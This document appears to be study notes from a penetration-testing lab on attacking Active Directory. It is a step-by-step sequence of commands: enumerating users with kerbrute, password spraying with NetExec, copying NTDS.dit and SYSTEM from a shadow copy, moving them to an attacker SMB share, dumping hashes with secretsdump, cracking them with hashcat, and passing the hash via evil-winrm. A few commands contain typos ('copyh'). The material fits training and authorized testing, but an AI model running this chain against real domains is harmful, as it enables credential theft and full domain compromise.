
## Overview

- When logging in to a domain-joined PC:
	  1) `lsass.exe` passes credentials to Windows Authentication Packages
	  2) Credentials get routed through NTLM or Kerberos
	  3) Uses Netlogon to send them to AD (Active Directory), `Ntdsa.dll`

- Once PC joins domain, it doesn't ask local SAM, it asks for Domain Controller instead
	- However to login to a local account, use the hostname before the username (Example: `WS01\nameofuser`)

---

## Dictionary attack against AD accounts using NetExec

- Can get rather noisy
- Usernames can be crafted based off researching for what employees work at a company

#### Common username crafting conventions

| Username convention                 | Practical example for `Jane Jill Doe` |
| ----------------------------------- | ------------------------------------- |
| `firstinitiallastname`              | jdoe                                  |
| `firstinitialmiddleinitiallastname` | jjdoe                                 |
| `firstnamelastname`                 | janedoe                               |
| `firstname.lastname`                | jane.doe                              |
| `lastname.firstname`                | doe.jane                              |
| `nickname`                          | doedoehacksstuff                      |
- Google domain names such as `@inlanefreight.com` can get valid emails

#### Creating Custom list of usernames through `username-anarchy`
```bash
./username-anarchy -i <INPUT FILE FOR NAMES)
```

#### Enumerating Users with kerbrute
```bash
./kerbrute_linux_amd64 userenum --dc <TARGET IP> --domain <DOMAIN NAME: EXAMPLE: inlanefreight.local> <FILE OF NAMES>
```

#### Enumerating Users with `netexec`
```bash
netexec smb 10.129.201.57 -u bwilliamson -p /usr/share/wordlists/fasttrack.txt
```

---

## Capturing `NTDS.dit`

- `NTDS.dit` is used to find and organize network resources
	- stored at `C:Windows/NTDS`

#### Connecting to DC with `evil-winrm`
```bash
evil-winrm -i <TARGET IP> -u <USERNAME> -p '<PASSWORD>'
```

#### Checking local group membership
```bash
net localgroup
```

#### Checking user account privileges including domain
```bash
net user bwilliamson
```

#### Creating shadow copy of `C:`
```bash
vssadmin CREATE SHADOW /For=C:
```

#### Copying `NTDS.dit` from the VSS
```bash
cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit <DIRECTORY TO PLACE NTDS.dit>
```

#### Copying `SYSTEM` from VSS
```bash
cmd.exe /c copyh \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows/System32\config\SYSTEM <DIRECTORY TO PLACE SYSTEM FILE>
```

#### Transferring `NTDS.dit` to attack host
```bash
cmd.exe /c move <WHERE NTDS LIVES> \\<ATTACKER IP>\<SMB SHARE NAME>
```

#### Extracting hashes from `NTDS.dit`
```bash
impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
```

#### Using `Netexec` to capture `NTDS.dit`
```bsah
netexec smb <TARGET IP> -u <USERNAME> -p <PASSWORD> -M ntdsutil
```


--- 

## Cracking Hashes

#### Using `hashcat`
```bash
sudo hashcat -m 1000 <HASH OR HASH FILE> <WORDLIST>
```

#### Passing the hash attack using `evil-winrm`
```bash
evil-winrm -i <TARGET IP> -u <USERNAME> -H <HASH TO PASS>
```